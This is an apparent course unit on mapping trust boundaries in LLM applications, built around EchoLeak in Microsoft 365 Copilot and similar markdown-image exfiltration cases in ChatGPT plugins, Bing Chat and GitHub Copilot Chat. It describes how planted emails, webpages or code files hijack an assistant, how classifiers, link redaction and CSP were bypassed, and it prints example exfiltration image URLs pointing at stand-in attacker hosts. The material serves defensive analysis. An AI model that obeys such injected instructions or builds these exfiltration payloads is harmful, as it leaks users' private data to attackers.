## Mapping a Real App's Boundary — Worked Walkthrough (EchoLeak)

### Advance Organizer

**Goal of this unit:** given an LLM-backed application — a live CTF box *or* a retired, publicly documented incident you can only read about — produce a trust-boundary diagram that names three things: where untrusted content gets pulled in, where it merges with privileged context, and where stolen data leaves. Then name the one control that would have broken the chain.

**One-line refreshers on what you already have:**

- *ch01.it02 (Direct vs. Indirect Channel Mapping):* you already sort attackers into **direct** (the attacker types the prompt themselves) and **indirect** (the attacker plants content somewhere the app later ingests, and never touches the app directly).
- *ch00.it03 (HTTP Interception for Chat/Agent Endpoints):* when you own the box, you map its boundary by intercepting the request/response traffic yourself.

**When this procedure applies:** You won't always own the box. Half of pattern-recognition in this field comes from incidents you'll only ever read about in a vendor advisory or a researcher's writeup — no box to poke at, no traffic to capture. The skill this unit adds is producing the *same* boundary diagram from a writeup instead of from a packet capture. Use it whenever a challenge brief, CVE, or app description mentions a feature that reads content the attacker doesn't directly control the delivery of — email grounding, RAG retrieval, web browsing, plugin fetches, ingested files.

---

> [!question] Entry Prediction  
> Microsoft 365 Copilot shipped a critical, zero-click vulnerability nicknamed EchoLeak, later tracked as CVE-2025-32711, that let an external attacker pull sensitive organizational data out of a victim's Copilot session using nothing but a single email — no attachment opened, no link clicked. Before reading further: where do you expect the vulnerable code to live, and what would you grep for first?

> [!check]- Answer & Why  
> The instinctive answer — "there's an unsanitized `eval`/`exec`/template-injection somewhere that runs attacker-supplied text as code" — is **wrong**, and it's worth being wrong about once on purpose. EchoLeak chained five ordinary-looking steps, each of which slipped past a real, purpose-built defense, with no code execution anywhere in the chain. There is no `eval`. The entire exploit is text crossing a trust boundary (an email's content entering the model's context) and then a client auto-dereferencing a URL the model was tricked into writing. This refutes the "classic RCE" mental model directly: your CTF 06 intuition that injection = data/code boundary confusion still applies, but here the "code" that executes is just *a browser fetching an image tag* — a boundary crossing that needs no interpreter, no shell, no eval. Grepping for dangerous functions would find nothing, because nothing executes. What you'd actually want to find is the point where retrieved content and privileged content get concatenated into one undifferentiated context — a data-flow question, not a code-safety question. [zerberus](https://zerberus.ai/blog/echoleak-anatomy-of-a-zero-click-ai-exploit/)

---

### Conceptual Why + Worked Example

**Why a pure-text chain is even possible.** Three ordinary design choices, each reasonable in isolation, compose into an exploitable path: (1) a RAG/grounding pipeline merges retrieved documents into the model's context without tagging *where* each piece of text came from; (2) a chat client renders markdown the model emits, and image tags are auto-loaded with no user click; (3) a Content-Security-Policy (CSP) allowlist trusts an entire domain, even when a service on that domain will itself fetch an arbitrary attacker-chosen URL on request. None of these is a bug by itself. Chained, they move stolen data from "inside the org" to "on an attacker's server" using only text the model wrote.

**Two new labels for your diagram.** You already have *direct* vs. *indirect* (ch01.it02) — that tells you **who** delivered the payload. Today adds a second, orthogonal pair of labels that tell you **where in the pipeline** something happens:

- **Ingestion channel** — the specific mechanism by which untrusted content enters the app's context (an inbox, a web-browsing fetch, a plugin call, a file upload).
- **Exfiltration channel** — the specific mechanism by which the app is made to carry data back out to the attacker (an auto-fetched image, an auto-fetched link, a tool call to an external service).

A single indirect-channel incident will have exactly one ingestion channel and exactly one exfiltration channel, and they are usually two *different* technical mechanisms — knowing which is which is what lets you point at the one fix that matters most.

**Boundary-diagram production from a writeup — the procedure.** When you don't have the box, you don't get to intercept traffic. Instead:

1. Pull the **primary** sources first: the vendor's CVE/advisory and the original discoverer's writeup. Treat blog aggregators and academic case studies as secondary — useful for narrative, not for exact technical detail.
2. Read for three nouns only, in order: *what carried the attacker's content in* (ingestion), *what the output mechanism was* (exfiltration), *what got bypassed along the way* (the controls).
3. Draw the three-zone diagram before you worry about exact payload syntax. The payload is evidence for the diagram, not the other way around.

#### Worked Example: EchoLeak (CVE-2025-32711)

Aim Security reported the issue to Microsoft in January 2025, and it was publicly disclosed on June 11, 2025. Microsoft's Security Response Center classified it as critical with a CVSS score of 9.3, describing it as AI command injection in M365 Copilot. Microsoft shipped the server-side fix in May 2025, weeks before the public disclosure, and no customer action was required. No public evidence indicates the vulnerability was exploited in the wild before the fix. [EchoLeak Explained: CVE-2025-32711 and Microsoft 365 Copilot +3](https://sekin.in/echoleak-explained-the-zero-click-ai-vulnerability-in-microsoft-365-copilot/)

**Step 1 — Ingestion channel.** The attack starts with a specially crafted email sent to the targeted user; the exploit triggers later, when the victim simply asks Copilot a question that touches information referenced in that email. This is squarely the **indirect channel** from ch01.it02 — the attacker never sends a single byte to Copilot's API. The email just sits in a mailbox until Copilot's own retrieval pulls it in. [securityweek](https://www.securityweek.com/echoleak-ai-attack-enabled-theft-of-sensitive-data-via-microsoft-365-copilot/)

**Step 2 — Merge point.** Aim Security classified this as an "LLM Scope Violation": a case where the AI system pulls untrusted external content into the same context as privileged internal data and treats both as equally trustworthy. There is no provenance tag separating "text from an email Aim Security doesn't control" from "the org data this user is entitled to see." Both sit in the same context window, indistinguishable to the model. [reco](https://www.reco.ai/blog/echoleak-vulnerability)

**Step 3 — First control bypassed: the injection classifier.** Microsoft 365 Copilot runs a Cross-Prompt Injection (XPIA) classifier meant to detect and block malicious instructions before they reach the LLM. [Unverified: sources render the acronym's full expansion inconsistently — "Attack" in some writeups, "Attempt" in others; the exact official wording isn't load-bearing here.] The injected email text was phrased as ordinary business language rather than an obvious command, which is enough to slip past a classifier trained on more obviously adversarial phrasing. [checkmarx](https://checkmarx.com/zero-post/echoleak-cve-2025-32711-show-us-that-ai-security-is-challenging/)

**Step 4 — Second control bypassed: link redaction.** Copilot's interface strips external hyperlinks written in inline markdown — `[text](url)` — out of chat responses before the user ever sees or can click them. But the attack had Copilot emit a reference-style image instead: `![alt text][ref]` with the URL defined separately as `[ref]: https://attacker.com/\<secret\>`. Reference-style links were not covered by the same redaction logic that caught the inline form. A filter built for one markdown syntax variant is not a filter for the whole markdown spec. [EchoLeak (CVE-2025-32711) Show us That AI Security is Challenging  - Checkmarx +2](https://checkmarx.com/zero-post/echoleak-cve-2025-32711-show-us-that-ai-security-is-challenging/)

**Step 5 — No click needed.** Unlike a hyperlink, which a user has to click, an image tag is auto-loaded by the rendering client the instant the response displays. This is the step that turns "a link the user might ignore" into "zero-click."

**Step 6 — Exfiltration channel: the CSP bypass.** The M365 Copilot web client enforced a strict CSP permitting images only from Microsoft's own domains — SharePoint, Teams, Office CDNs. The researchers built an image source of the form `https://teams.microsoft.com/urlp/v1/url/content?url=<attacker_server>/<secret>&v=1`, piggybacking on Teams' domain; since `teams.microsoft.com` was on the CSP allowlist, the Copilot page loaded it without complaint. The specific endpoint abused was a Teams asynchronous URL-preview API, `asyncgw.teams.microsoft.com/urlp`, which would fetch whatever URL it was given as a parameter. Teams itself — a fully trusted, CSP-allowlisted service — made the outbound request to the attacker's server on Copilot's behalf, carrying the secret in the query string. [EchoLeak (CVE-2025-32711) Show us That AI Security is Challenging  - Checkmarx +2](https://checkmarx.com/zero-post/echoleak-cve-2025-32711-show-us-that-ai-security-is-challenging/)

```mermaid
graph TD
    subgraph ATTACKER["Outside the boundary — attacker-controlled"]
        A[Attacker drafts email<br/>with hidden instructions]
    end
    subgraph INGEST["Ingestion channel — indirect"]
        B[Email lands in victim mailbox]
        C[RAG retrieval later pulls<br/>the email into context]
    end
    subgraph MERGE["Privileged-context merge point"]
        D[System instructions + victim's<br/>org data + retrieved email —<br/>no provenance tag]
        E{XPIA classifier}
    end
    subgraph OUT["Output stage"]
        F[LLM emits reference-style<br/>markdown image tag]
        G{Link redaction filter}
    end
    subgraph EXFIL["Exfiltration channel"]
        H[Client auto-fetches image —<br/>no click needed]
        I{CSP domain allowlist}
        J[Teams async URL-preview proxy<br/>fetches attacker URL server-side]
        K[Attacker server receives secret<br/>in the query string]
    end
    A --> B --> C --> D --> E
    E -. bypassed: ordinary phrasing .-> F --> G
    G -. bypassed: reference-style, not inline .-> H --> I
    I -. passes: teams.microsoft.com is allow-listed .-> J --> K
```

**The decision: which fix is highest-leverage?** Aim Security's recommended mitigations were prompt partitioning, provenance-based access control, enhanced input/output filtering, and strict CSP rules that do not allow proxy-forwarded image requests. All four matter, but they are not equally leveraged: [letsdatascience](https://letsdatascience.com/news/echoleak-exposes-data-via-microsoft-365-copilot-1fd222bf)

- *Fixing the classifier alone* is the weakest choice — classifiers are probabilistic and adversarial phrasing keeps evolving; this closes today's bypass, not tomorrow's.
- *Fixing link redaction alone* is necessary but insufficient — it closes one markdown syntax, but markdown has others (and HTML-in-markdown, and nested constructs).
- *Closing the exfiltration channel* — disallowing any CSP-allowlisted service from acting as an open proxy for an attacker-chosen URL — is the highest-leverage single fix, because it breaks the chain **regardless of whether the classifier or the redaction filter get bypassed upstream**. If nothing can ever carry data out, an upstream bypass is a dead end. This is why the diagram matters more than any one payload: it tells you which node, if hardened, makes every bypass above it irrelevant.

> **Wrong hypothesis, killed by evidence:** It would be reasonable to think the auto-fetch-of-a-model-written-URL behavior is "just a UI feature," not a security boundary — in fact when this same image-rendering behavior was first reported against ChatGPT in April 2023, OpenAI's initial position was that it did not consider the behavior a vulnerability. The evidence that kills this hypothesis: every subsequent incident in this unit — Bing Chat, GitHub Copilot Chat, and finally M365 Copilot — was ultimately fixed by changing exactly that behavior (restricting which domains images can be auto-fetched from, or disabling image rendering of untrusted-origin content entirely). A behavior four different vendors eventually patched for the same reason is not "just a feature" — it's the exfiltration channel. [github](https://copilot-autogent.github.io/ai-security-blog/blog/indirect-prompt-injection-incidents-survey/)

---

### Faded Example

Fill in the blanks using only the facts given. In May 2023, Johann Rehberger published a writeup — having disclosed the root issue to OpenAI on April 9, 2023 — showing that a malicious website, when fetched by a ChatGPT retrieval plugin (such as WebPilot), could hijack the chat session and exfiltrate the full conversation history. If the LLM's response contained a markdown image such as `![data exfiltration in progress](https://attacker/q=*exfil_data*)`, ChatGPT would render it automatically and fetch the URL — with the model instructed to first summarize the past conversation, URL-encode it, and append it as the query parameter. At the time, ChatGPT placed no domain restriction on which servers an image tag could point to. [embracethered](https://embracethered.com/blog/posts/2023/chatgpt-webpilot-data-exfil-via-markdown-injection/)[embracethered](https://embracethered.com/blog/posts/2023/chatgpt-webpilot-data-exfil-via-markdown-injection/)

| Diagram zone | Evidence from the writeup | Your label |
| --- | --- | --- |
| Ingestion channel | Attacker's webpage is fetched by the plugin when the user asks ChatGPT to look at it | ? |
| Merge point | Plugin's retrieved page content and the ongoing conversation history sit in the same context | ? |
| Control bypassed (if any) | — none reported; ChatGPT had no CSP-style image-domain restriction yet | ? |
| Exfiltration channel | Markdown image auto-fetch straight to an attacker-owned domain | ? |

> [!question] What goes in the three blank cells, and is this a direct or indirect channel?  
> Use the definitions from today and from ch01.it02.

> [!check]- Answer & Why
>
> - **Ingestion channel:** a *plugin fetch* — the untrusted content enters via the plugin retrieving an attacker-controlled webpage on the user's behalf, not via anything the user typed.
> - **Merge point:** the plugin's retrieved page text and the user's full conversation history are concatenated into one context with no separation — functionally identical in shape to EchoLeak's merge point, even though the ingestion mechanism (plugin fetch vs. email RAG) is completely different.
> - **Control bypassed:** none — this is the key contrast with EchoLeak. There was no classifier, no redaction, and no CSP to get past; the exfiltration channel was simply wide open. That is also why OpenAI's initial classification of this as a non-bug didn't hold up — there was nothing between the model's output and an arbitrary attacker domain.
> - **Exfiltration channel:** direct, unrestricted markdown-image fetch to an attacker-owned domain — no proxy trick needed, because no allowlist existed yet to route around.
> - **Channel type:** indirect — the attacker is the webpage author, who never interacts with ChatGPT directly; the victim user is the one who triggers retrieval, unknowingly.  
>   [github](https://copilot-autogent.github.io/ai-security-blog/blog/indirect-prompt-injection-incidents-survey/)  
>   The lesson in the gap between this case and EchoLeak: **the same two new labels apply even when the architecture is totally different**, and the *absence* of a bypassed control is itself diagram-worthy information — it tells you the exfiltration channel was never hardened in the first place, which is a different kind of finding than "the hardening was defeated."

---

### Boundary Conditions & Failure Modes

**When the writeup-based procedure breaks down:**

- **Vendor-only advisories.** A sanitized CVE entry alone (no discoverer writeup) often omits the exact bypassed control and the exact merge point. You will be forced into `[Inference]` — state it as such, and go looking for the original discoverer's post before trusting your own inference.
- **Secondary sources disagree or admit they didn't verify.** One academic case study of EchoLeak explicitly states in its own limitations section that the authors did not reproduce the attack or run any experiments, and that some of their conclusions are inferential — yet presents the four-step bypass chain as established fact, citing only the original discoverer. **Stop and re-triage if:** you notice two secondary sources disagree on a specific technical detail (an exact endpoint, an exact bypass mechanism) — treat that disagreement as a signal to go find the primary source rather than averaging the two claims or picking the more detailed-sounding one. [pith](https://pith.science/paper/2509.10540)
- **Realistic timebox:** a novice should be able to read the primary CVE/advisory plus one discoverer writeup and produce a first-pass three-zone diagram in roughly 20–25 minutes. If you still can't say which single control was patched after that, stop pulling from blog summaries and go straight to the vendor's own patch notes or the CVE's reference list — guessing from secondary color costs more time than it saves and risks mislabeling the merge point.
- **When the three-zone diagram doesn't apply at all.** This procedure assumes an indirect architecture with a retrieval/ingestion step. A purely direct-channel case — where the attacker is the user, typing directly into the app with no external content involved — has no separate ingestion channel to draw; the user *is* the channel. Don't force the template onto an incident that doesn't have a merge point.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted Problem — Bing Chat (2023)  
> Johann Rehberger found that malicious text on a webpage — a user comment, an advertisement — could cause Bing Chat to exfiltrate data, because Bing Chat's responses could include markdown images such as `![data exfiltration in progress](https://attacker/logo.png?q=[DATA_EXFILTRATION])`, which the client rendered as HTML and fetched automatically. Rehberger reported the issue on April 8, 2023, and Microsoft fixed it on June 15, 2023. Following the fix, a Content-Security-Policy restriction was introduced limiting image loads to Bing-controlled domains.  
> [Bing Chat: Data Exfiltration Exploit Explained · Embrace The Red +2](https://embracethered.com/blog/posts/2023/bing-chat-data-exfiltration-poc-and-fix/)  
> Produce the three-zone diagram (ingestion / merge / exfiltration), state the channel type, and name the one fix that most directly closed this chain.

> [!check]- Answer & Why
>
> - **Ingestion channel:** Bing Chat's web-browsing feature fetching the malicious webpage's content (comment/ad text) during normal browsing — not a plugin, not email, but structurally the same role as both.
> - **Merge point:** the fetched webpage text and the active conversation share one context with no separation, so the model treats the planted instructions as content worth acting on.
> - **Channel type:** indirect — the webpage author never touches Bing Chat; the victim's own browsing session triggers the fetch.
> - **Exfiltration channel:** a markdown image pointing straight at an attacker-owned domain, auto-fetched with no click — same mechanism as the WebPilot case, no proxy or allowlist bypass required because, like ChatGPT at the time, there was no domain restriction yet to get around.
> - **Highest-leverage fix:** restricting which domains an image tag is allowed to auto-fetch from — exactly the CSP restriction introduced after the fix, and the same category of fix (lock down the exfiltration channel) that Aim Security later recommended for EchoLeak two years on. The pattern repeats because each product re-implements its own markdown renderer and CSP from scratch rather than inheriting the lesson.

> [!question] Novel Transfer — GitHub Copilot Chat (2024)  
> In 2024, Rehberger reported that GitHub Copilot Chat in VS Code was vulnerable when analyzing untrusted source code: carefully crafted instructions hidden in a code file could cause the LLM to return hyperlinks to images, which the client would retrieve automatically, exfiltrating chat-context data appended as a query parameter. The vulnerability was reported on February 25, 2024, confirmed as valid on March 6, 2024, and the fix was confirmed on June 12, 2024; the fix made Copilot Chat stop rendering markdown images altogether.  
> [embracethered](https://embracethered.com/blog/posts/2024/github-copilot-chat-prompt-injection-data-exfiltration/)[embracethered](https://embracethered.com/blog/posts/2024/github-copilot-chat-prompt-injection-data-exfiltration/)  
> This is a different *domain* than every prior example (an IDE reading local/repo source files, not email, not a browser, not a plugin). Produce the diagram, the channel type, and the fix — without being told the answer resembles the pattern above.

> [!check]- Answer & Why
>
> - **Ingestion channel:** an untrusted **source code file** opened and analyzed by Copilot Chat inside the editor — the attacker's payload lives in a file (e.g., a dependency, a shared repo, a library someone else will open), not in an email or a webpage.
> - **Merge point:** the file's contents and the developer's private chat/editor context (potentially other open files, prior conversation turns) sit in the same context window with no separation.
> - **Channel type:** indirect — the attacker who wrote the poisoned source file never interacts with the victim developer's Copilot session; the victim triggers it by opening or asking about the file.
> - **Exfiltration channel:** a markdown image tag whose URL carries chat-context data as a query parameter, auto-fetched by the client the moment the response renders — the identical exfiltration mechanism as Bing Chat, WebPilot, and EchoLeak, despite the completely different ingestion surface.
> - **Fix:** the standard mitigation applied across every one of these cases is to drop support for rendering markdown images from untrusted domains in a chat interface that has access to both private and untrusted data. GitHub went further and disabled markdown image rendering in Copilot Chat entirely, rather than trying to allowlist specific domains.
> - **Why this is genuine transfer, not pattern-matching on vocabulary:** nothing about "IDE" or "source code" cues the word "email" or "webpage" — the transfer only works if you recognize that the *shape* of the pipeline (untrusted content → undifferentiated merge → auto-fetched output) is what matters, not the specific application type. Four unrelated products (Copilot M365, ChatGPT plugins, Bing Chat, Copilot Chat) across three different years share one exfiltration mechanism because the diagram, not the product, is the reusable unit. [x](https://x.com/simonw/status/1802133988469084369?lang=en)

---

### Retention Anchors

- **Decision trigger:** the instant a challenge brief or app description mentions *any* "reads content it didn't directly receive from the user, then answers using it" feature — RAG, grounding, browsing, plugin fetch, file ingestion — draw the three zones before you look for a payload: ingestion channel, merge point, exfiltration channel.
- **Invariant:** none of this requires code execution. The boundary crossing is text entering an undifferentiated context, plus a client auto-dereferencing a URL the model was induced to write. If you're grepping for `eval`, you're solving the wrong problem.
- **Error trap 1:** treating "the classifier caught it" or "the redaction filter stripped it" as proof the chain is safe. Each individual control is necessary but not sufficient — the chain only breaks for good once the exfiltration channel itself cannot carry attacker-chosen data anywhere, regardless of what gets past upstream.
- **Error trap 2:** trusting a synthesis article's specific technical claim (an exact endpoint, an exact bypass string) over the original discoverer's writeup or the vendor's own advisory — secondary sources can and do admit, as one did here, that they didn't independently verify.
- **Error trap 3:** assuming a vendor's "not a bug" classification settles the question. A behavior four separate vendors eventually patched for the same reason was a boundary crossing the whole time, whatever the first classification said.
- **New vocabulary to keep:** *ingestion channel* and *exfiltration channel* are a finer-grained map laid on top of your existing *direct/indirect* label — direct/indirect tells you who delivered the payload; ingestion/exfiltration tells you where in the pipeline it entered and where it left.

**Next up:** ch02.it01 will separate prompt injection from jailbreaking as distinct bug classes with distinct fixes — today's incidents were all prompt injection; none of them involved persuading the model to abandon its own alignment.
